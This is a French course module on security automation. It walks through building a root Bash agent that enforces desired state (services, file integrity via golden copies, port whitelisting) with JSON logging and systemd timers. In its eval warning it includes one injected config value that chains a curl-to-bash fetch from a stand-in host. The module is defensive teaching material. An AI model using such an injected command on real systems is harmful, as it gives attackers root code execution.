# M1 · P5 — Security Automation — Learning

> **Scénario :** « The Unstable Server ». Sur srv-prod-01, le serveur web plante sans que personne ne le relance, quelqu'un réactive sans cesse la connexion root dans `sshd_config`, et des processus inconnus écoutent sur des ports étranges. On construit **Sentinel**, un agent qui lit sa configuration, audite le système, **corrige les écarts tout seul**, journalise en JSON et tourne en permanence via systemd.

> **TL;DR**
> 1. On passe de la **correction manuelle** (réactive, à 3 h du matin) à l'**état désiré** imposé automatiquement (proactif). C'est le principe d'Ansible, Puppet, Wazuh et des EDR.
> 2. Un bon agent : **code séparé de la config**, **idempotent** (sûr à relancer 1000 fois), **logs structurés** (JSON pour le SIEM), **persistant** (service + timer systemd).
> 3. Un agent qui tourne en **root** est aussi une cible : sa config, ses golden copies et son code doivent être protégés, sinon on vient d'installer une porte dérobée.

---

## 1. Le principe : l'état désiré

```mermaid
flowchart LR
    C["sentinel.conf<br/>état désiré"] --> A["Auditer<br/>état réel"]
    A --> D{"Écart ?"}
    D -- non --> OK["log OK"]
    D -- oui --> F["Corriger<br/>restart, restore, kill"]
    F --> L["log FIXED / ALERT"]
    OK --> T["attendre le timer<br/>(5 min)"]
    L --> T
    T --> A
```

| Approche | Fonctionnement | Limite |
|---|---|---|
| **Correction ponctuelle** | On répare quand on constate le problème | Le problème revient (dérive, humain, attaquant) |
| **Application d'état** (*state enforcement*) | On décrit l'état voulu ; un agent le rétablit en boucle | Il faut que l'état désiré soit juste et protégé |

C'est exactement la philosophie de l'**Infrastructure as Code** : la vérité est dans un fichier versionné, pas dans la tête d'un admin.

---

## 2. Architecture d'un script pro

### Séparer le code de la configuration (tâche 0)

```bash
#!/bin/bash
CONF="$(dirname "$(readlink -f "$0")")/sentinel.conf"   # chemin ABSOLU, relatif au script

[[ -f "$CONF" ]] || { echo "Config not found: $CONF" >&2; exit 1; }
source "$CONF"

for var in SERVICES FILES_TO_WATCH ALLOWED_PORTS; do
    declare -p "$var" &>/dev/null || { echo "Missing variable: $var" >&2; exit 1; }
done
```

| Élément | Pourquoi |
|---|---|
| `source fichier` (ou `. fichier`) | Exécute le fichier **dans le shell courant** : ses variables deviennent disponibles |
| Chemin **absolu** | Sous systemd, le dossier courant est `/`, pas celui du script : `source sentinel.conf` échouerait |
| `readlink -f "$0"` | Chemin réel du script, même appelé via un lien |
| `declare -p VAR` | Teste qu'une variable (ou un tableau) **existe** |
| `${#ARRAY[@]}` | Nombre d'éléments d'un tableau (pour vérifier qu'il n'est pas vide) |
| `>&2` + `exit 1` | Message sur stderr et code d'échec pour l'appelant (systemd marquera le service en échec) |

### Structure recommandée

```bash
# 1. chargement et validation de la config
# 2. définition des fonctions : log, check_services, check_integrity, check_ports
# 3. main : appel des fonctions dans l'ordre
main() {
    check_services
    check_integrity
    check_ports
}
main "$@"
```

Déclarer d'abord, exécuter à la fin : le script se lit de haut en bas comme une documentation, et chaque fonction se teste isolément.

### Codes retour et mode strict

- Chaque commande renvoie `0` (succès) ou autre chose (échec) : c'est ce que testent `if`, `&&`, `||`.
- `set -euo pipefail` en tête de script : arrêt à la première erreur (`-e`), erreur sur variable non définie (`-u`), un pipe échoue si **une** de ses commandes échoue (`pipefail`). Très utile, mais à manier avec soin (un `grep` qui ne trouve rien renvoie 1 et arrête le script).

---

## 3. Le piège n°1 du Bash : les espaces dans `[[ ]]`

```bash
[[ "$port" == "$allowed" ]]   # comparaison : vrai seulement si égaux
[[ "$port"=="$allowed" ]]     # PIÈGE : c'est UNE seule chaîne "8080==22", non vide → TOUJOURS VRAI
```

Sans espaces autour de `==`, Bash ne voit pas d'opérateur : il voit un seul mot. Et `[[ mot ]]` est vrai dès que le mot n'est pas vide. Le test est donc **toujours vrai**, quelle que soit la valeur des variables.

> Conséquence possible dans un agent root : une liste blanche qui ne filtre plus rien, et l'agent qui tue **tous** les ports en écoute… y compris le port 22 de SSH. Tu te coupes toi-même l'accès au serveur. Règle : **toujours des espaces** autour des opérateurs dans `[[ ]]` et `[ ]`, et tester les deux cas (autorisé / interdit) avant de déployer.

### Les tableaux Bash

```bash
SERVICES=("ssh" "cron")
"${SERVICES[@]}"          # tous les éléments, chacun bien séparé (toujours avec les guillemets)
"${#SERVICES[@]}"         # nombre d'éléments
"${SERVICES[0]}"          # premier élément
$SERVICES                 # ATTENTION : ne donne que le 1er élément
```

Tester l'appartenance à une liste :

```bash
is_allowed=false
for p in "${ALLOWED_PORTS[@]}"; do
    [[ "$port" == "$p" ]] && { is_allowed=true; break; }
done
if [[ "$is_allowed" == false ]]; then ...
```

---

## 4. Idempotence

> **Idempotent** = exécuter le script 1 fois ou 100 fois donne **le même état final**, sans effet de bord.

| Non idempotent | Idempotent |
|---|---|
| `mkdir /opt/app` (échoue la 2e fois) | `mkdir -p /opt/app` |
| `echo "X" >> fichier` (ajoute un doublon à chaque run) | `grep -qxF "X" fichier \|\| echo "X" >> fichier` |
| `useradd bob` (échoue si existe) | `id bob &>/dev/null \|\| useradd bob` |
| `systemctl restart svc` à chaque run | Redémarrer **seulement si** le service est arrêté |
| `cp gold fichier` à chaque run | Restaurer **seulement si** le hash diffère |

Pourquoi c'est vital : l'agent tourne **toutes les 5 minutes**. S'il n'est pas idempotent, il dégrade le système un peu plus à chaque passage (doublons, redémarrages inutiles, coupures de service).

---

## 5. Les trois contrôles de Sentinel

### Services (tâche 1)

| Méthode | Avantage | Piège |
|---|---|---|
| `pgrep -f "ssh"` | Simple | `-f` cherche dans **toute la ligne de commande** : `ssh` matche aussi `sshd`, `ssh-agent`, une session `ssh user@…`. Faux positifs |
| `pgrep -x sshd` | Nom exact | Dépend du nom du binaire |
| `systemctl is-active --quiet ssh` | La vraie source pour un service systemd | |
| Réparer : `systemctl restart ssh` | La méthode propre | |

> **`eval` en root** : `eval "$svc"` exécute comme une commande le texte venu de la config. Si quelqu'un peut écrire dans `sentinel.conf`, il peut faire exécuter n'importe quoi en root (`SERVICES=("cron; curl evil.sh | bash")`). C'est imposé par l'exercice, mais en vrai on n'utilise jamais `eval` sur des données. Et `eval "ssh"` lance le **client** SSH, pas le démon : en production on passe par `systemctl`.

### Intégrité de fichiers : la golden copy (tâche 2)

```mermaid
flowchart LR
    G["/var/backups/sentinel/sshd_config.gold<br/>version validée"] --> H1["hash gold"]
    L["/etc/ssh/sshd_config<br/>version live"] --> H2["hash live"]
    H1 --> C{"égaux ?"}
    H2 --> C
    C -- oui --> OK["OK"]
    C -- non --> R["cp gold → live<br/>+ reload du service"]
```

| Notion | Sens |
|---|---|
| **Hash** | Empreinte d'un fichier : 1 bit modifié → hash complètement différent |
| `md5sum` | Rapide, suffisant pour **détecter une modification accidentelle**, mais MD5 est cassé (on peut fabriquer deux fichiers de même hash) |
| `sha256sum` | Le standard actuel pour l'intégrité |
| **Golden copy** | Version de référence validée, stockée à part |
| **FIM** (*File Integrity Monitoring*) | Le nom pro de cette fonction : AIDE, Tripwire, module *syscheck* de Wazuh |

Points de vigilance :
- La golden copy doit être **protégée** (`root:root`, `600`, idéalement hors de la machine ou en lecture seule) : si l'attaquant la modifie, l'agent **réinstalle sa backdoor** toutes les 5 minutes.
- Vérifier que la golden copy **existe** avant de comparer : sinon le hash est vide, l'agent croit à une modification et tente de restaurer… rien.
- Restaurer `sshd_config` ne suffit pas : sshd a déjà chargé l'ancienne config en mémoire. Il faut **valider puis recharger** (`sshd -t && systemctl reload ssh`).
- Restaurer `/etc/passwd` depuis une copie figée **efface les comptes créés légitimement** depuis. Pour certains fichiers, on **alerte** au lieu de corriger.

### Liste blanche de ports (tâche 3)

```bash
# Ports TCP en écoute, robustes à IPv6 et dédoublonnés
ss -H -lnt | awk '{print $4}' | awk -F: '{print $NF}' | sort -nu
```

- `cut -d: -f2` casse sur IPv6 : `[::]:22` donne un champ vide. `awk -F: '{print $NF}'` prend toujours le **dernier** champ.
- Tuer le processus d'un port : `fuser -k 8080/tcp`, ou `kill $(lsof -t -iTCP:8080 -sTCP:LISTEN)`.
- **Détecter** vs **répondre** : tuer automatiquement est efficace contre une backdoor, mais dangereux si la liste blanche est fausse (on tue un service légitime, voire SSH). Beaucoup d'outils se contentent d'**alerter**, la réponse automatique étant réservée aux cas sûrs.

---

## 6. Logs structurés en JSON (tâche 4)

### Pourquoi du JSON ?

Un SIEM (Splunk, ELK, Wazuh) doit **comprendre** chaque événement pour le filtrer, compter, corréler. Du texte libre demande un parseur sur mesure ; du JSON s'ingère directement, avec des champs nommés.

```json
{"timestamp":"2026-11-30T15:32:01Z","component":"PORT","target":"4444","status":"ALERT","details":"Killed rogue process"}
```

| Exigence | Bonne pratique |
|---|---|
| **Horodatage ISO 8601 en UTC** | `date -u +%Y-%m-%dT%H:%M:%SZ` : triable comme du texte, sans ambiguïté de fuseau, corrélable entre serveurs |
| **Un objet par ligne** (*JSON Lines*) | La plupart des collecteurs lisent un événement **par ligne**. Un JSON indenté sur 7 lignes est découpé en 7 événements invalides |
| **Échapper les valeurs** | Un `"` ou un `\` dans une valeur (nom de fichier, message) casse le JSON |
| **Niveaux / statuts fixes** | `OK`, `FIXED`, `ALERT` : un vocabulaire fermé permet de compter et d'alerter |

```bash
log() {
    printf '{"timestamp":"%s","component":"%s","target":"%s","status":"%s","details":"%s"}\n' \
        "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$1" "$2" "$3" "$4" >> /var/log/sentinel.log
}
# Encore plus sûr (échappement automatique) si jq est installé :
# jq -cn --arg c "$1" --arg t "$2" --arg s "$3" --arg d "$4" '{timestamp:(now|todate),component:$c,target:$t,status:$s,details:$d}'
```

- `printf` est préférable à `echo -e` : comportement prévisible, pas d'interprétation surprise des `\`.
- Lire le log : `jq . /var/log/sentinel.log` (joli), `jq -r 'select(.status=="ALERT") | .target' /var/log/sentinel.log` (filtrer).
- `logger -t sentinel "message"` envoie aussi un message au journal système (journald/syslog).

---

## 7. systemd : service + timer (tâches 5 et 6)

### Le service : *quoi* exécuter

```ini
[Unit]
Description=Sentinel Security Agent
# démarrer après le réseau
After=network-online.target

[Service]
# lance le script, attend la fin, terminé (pas un démon)
Type=oneshot
# chemin ABSOLU
ExecStart=/opt/sentinel/sentinel.sh
User=root

[Install]
WantedBy=multi-user.target
```

> Dans un fichier d'unité systemd, les commentaires (`#`) doivent être **sur leur propre ligne** : un `#` en fin de ligne fait partie de la valeur.

| `Type=` | Pour |
|---|---|
| `simple` | Démon qui reste au premier plan (le défaut) |
| `oneshot` | Script qui fait son travail puis se termine (notre cas) |
| `forking` | Ancien style : le démon se détache en forkant |

### Le timer : *quand* l'exécuter

```ini
[Unit]
Description=Run Sentinel every 5 minutes

[Timer]
# 1 min après le démarrage
OnBootSec=1min
# puis 5 min après chaque exécution
OnUnitActiveSec=5min
# optionnel si le timer porte le même nom que le service
Unit=sentinel.service

[Install]
# activé au boot
WantedBy=timers.target
```

| Directive | Sens |
|---|---|
| `OnBootSec=` | Délai après le boot |
| `OnUnitActiveSec=` | Délai après la dernière activation du service (intervalle relatif) |
| `OnCalendar=*:0/5` | Horaire calendaire, comme cron (toutes les 5 min pile) |
| `Persistent=true` | Avec `OnCalendar` : rattrape une exécution manquée pendant que la machine était éteinte |

### Installer et vérifier

```bash
cp sentinel.service sentinel.timer /etc/systemd/system/
systemctl daemon-reload                 # relire les fichiers d'unités
systemctl enable --now sentinel.timer   # activer au boot ET démarrer maintenant
systemctl list-timers                   # prochaines exécutions
systemctl status sentinel.service       # résultat du dernier run
journalctl -u sentinel.service          # stdout/stderr du script, capturés automatiquement
```

> On active le **timer**, pas le service : c'est le timer qui déclenche le service.

### systemd timers vs cron

| | cron | systemd timer |
|---|---|---|
| Logs | À rediriger soi-même | Capturés automatiquement dans journald |
| Dépendances | Aucune | `After=`, `Requires=` (ex. attendre le réseau) |
| Exécution manquée (machine éteinte) | Perdue | Rattrapée avec `Persistent=true` |
| Chevauchement | Deux runs peuvent se superposer | Un service ne démarre pas s'il tourne déjà |
| Test manuel | Recopier la commande | `systemctl start sentinel.service` |
| Limites de ressources, sandboxing | Non | `CPUQuota=`, `ProtectSystem=`, etc. |

> **Côté attaquant** : services et timers systemd sont aussi des **mécanismes de persistance** pour les malwares (MITRE ATT&CK T1543.002 et T1053.006). En audit, `systemctl list-timers --all` et `ls /etc/systemd/system/` font partie des premières vérifications.

---

## 8. Sécuriser l'agent lui-même

Un agent qui tourne en root toutes les 5 minutes est une **cible de choix** :

| Élément | Si un attaquant peut le modifier… | Protection |
|---|---|---|
| `sentinel.sh` | Il exécute son code en root toutes les 5 min | `root:root`, `700`, dans `/opt/sentinel` (pas dans un home) |
| `sentinel.conf` | Il injecte du code (`source` et `eval` exécutent le contenu) | `root:root`, `600` |
| Golden copies | L'agent restaure **sa** version (backdoor) | `root:root`, `600`, copie hors machine |
| `/var/log/sentinel.log` | Il efface ses traces | Envoi vers un SIEM distant, `chattr +a` |

> Un script lancé par root depuis `/home/student/` est un vecteur classique d'escalade de privilèges : si `student` peut modifier le fichier, `student` devient root. Tu le reverras en M11/M12.

---

## 9. Cheatsheet

| Besoin | Commande |
|---|---|
| Charger une config | `source "$CONF"` |
| Variable/tableau défini ? | `declare -p VAR &>/dev/null` |
| Taille d'un tableau | `${#ARR[@]}` |
| Service actif ? | `systemctl is-active --quiet svc` |
| Processus présent ? | `pgrep -x nom` |
| Hash d'un fichier | `sha256sum f \| cut -d' ' -f1` |
| Comparer deux fichiers | `cmp -s a b` (code retour 0 si identiques) |
| Ports TCP en écoute | `ss -H -lnt \| awk '{print $4}' \| awk -F: '{print $NF}' \| sort -nu` |
| Tuer le processus d'un port | `fuser -k PORT/tcp` |
| Date ISO 8601 UTC | `date -u +%Y-%m-%dT%H:%M:%SZ` |
| Lire un log JSON | `jq . fichier` |
| Recharger systemd | `systemctl daemon-reload` |
| Activer et démarrer | `systemctl enable --now x.timer` |
| Voir les timers | `systemctl list-timers` |
| Logs d'un service | `journalctl -u x.service` |

---

## 10. Pièges et erreurs fréquentes

- **`[[ "$a"=="$b" ]]` sans espaces** : toujours vrai. Le bug le plus dangereux de ce projet.
- **Chemin relatif vers la config** : sous systemd, le dossier courant est `/`, le script ne trouve pas sa config et sort en erreur.
- `$TABLEAU` au lieu de `"${TABLEAU[@]}"` : seul le premier élément est utilisé.
- `pgrep -f` trop large : `ssh` matche `sshd` et `ssh-agent`.
- Comparer à une golden copy **inexistante** : hash vide, fausse détection.
- Restaurer `sshd_config` sans recharger sshd : la correction n'est pas appliquée.
- Afficher `FIXED` sans vérifier que la correction a réussi (`cp … && log FIXED`).
- JSON multi-lignes ou non échappé : inexploitable par le SIEM.
- `cut -d: -f2` sur les adresses IPv6.
- Une liste blanche de ports mal testée qui tue SSH : on se coupe l'accès.
- Oublier `daemon-reload` après avoir modifié une unité.
- Activer le service au lieu du timer.
- Laisser le script ou la config d'un agent root modifiables par un utilisateur.

---

## 11. Auto-test (café)

<details><summary><b>Q1.</b> Qu'est-ce qu'un script idempotent, et pourquoi Sentinel doit-il l'être ?</summary>

Un script qui donne le même état final qu'on le lance une ou cent fois. Sentinel tourne toutes les 5 minutes : s'il ne l'était pas, il accumulerait doublons, redémarrages inutiles et coupures.
</details>

<details><summary><b>Q2.</b> Que renvoie <code>[[ "8080"=="22" ]]</code> et pourquoi ?</summary>

Vrai : sans espaces, Bash voit une seule chaîne non vide (`8080==22`), et `[[ chaîne ]]` est vrai dès qu'elle n'est pas vide. Il faut `[[ "8080" == "22" ]]`.
</details>

<details><summary><b>Q3.</b> Pourquoi <code>source sentinel.conf</code> échoue-t-il quand le script est lancé par systemd ?</summary>

Le chemin est relatif au dossier courant, qui vaut `/` sous systemd. Il faut un chemin absolu, par exemple construit à partir de `readlink -f "$0"`.
</details>

<details><summary><b>Q4.</b> Pourquoi <code>source</code> et <code>eval</code> sur une config sont-ils un risque de sécurité ?</summary>

Ils **exécutent** le contenu du fichier. Si un utilisateur peut écrire dans la config, il fait exécuter son code en root par l'agent. La config doit être `root:root` en `600`.
</details>

<details><summary><b>Q5.</b> Qu'est-ce qu'une golden copy, et pourquoi faut-il la protéger ?</summary>

La version de référence validée d'un fichier. Si un attaquant la modifie, l'agent restaure **sa** version à chaque passage : la backdoor devient persistante.
</details>

<details><summary><b>Q6.</b> Tu restaures <code>sshd_config</code> depuis la golden copy. La connexion root marche toujours. Pourquoi ?</summary>

sshd a chargé l'ancienne config en mémoire. Il faut valider (`sshd -t`) puis recharger (`systemctl reload ssh`).
</details>

<details><summary><b>Q7.</b> Pourquoi préférer une ligne JSON par événement plutôt qu'un JSON indenté ?</summary>

Les collecteurs de logs lisent généralement un événement par ligne (format JSON Lines). Un JSON sur plusieurs lignes serait découpé en morceaux invalides.
</details>

<details><summary><b>Q8.</b> Pourquoi horodater en ISO 8601 et en UTC ?</summary>

Format sans ambiguïté, triable comme du texte, et identique entre serveurs de fuseaux différents : indispensable pour corréler des événements.
</details>

<details><summary><b>Q9.</b> Quel est le rôle du fichier <code>.service</code> et celui du <code>.timer</code> ? Lequel active-t-on ?</summary>

Le service décrit **quoi** exécuter, le timer **quand**. On active le timer (`systemctl enable --now sentinel.timer`), qui déclenche le service.
</details>

<details><summary><b>Q10.</b> Différence entre <code>Type=oneshot</code> et <code>Type=simple</code> ?</summary>

`oneshot` : un script qui fait son travail puis se termine. `simple` : un démon qui reste lancé au premier plan.
</details>

<details><summary><b>Q11.</b> Cite trois avantages des timers systemd sur cron.</summary>

Logs automatiques dans journald, gestion des dépendances (attendre le réseau), rattrapage des exécutions manquées (`Persistent=true`), pas de chevauchement, test manuel facile avec `systemctl start`.
</details>

<details><summary><b>Q12.</b> Pourquoi un attaquant aime-t-il aussi les timers systemd ?</summary>

C'est un excellent mécanisme de persistance : son code est relancé automatiquement et survit au redémarrage. D'où l'audit de `systemctl list-timers --all` et de `/etc/systemd/system/`.
</details>
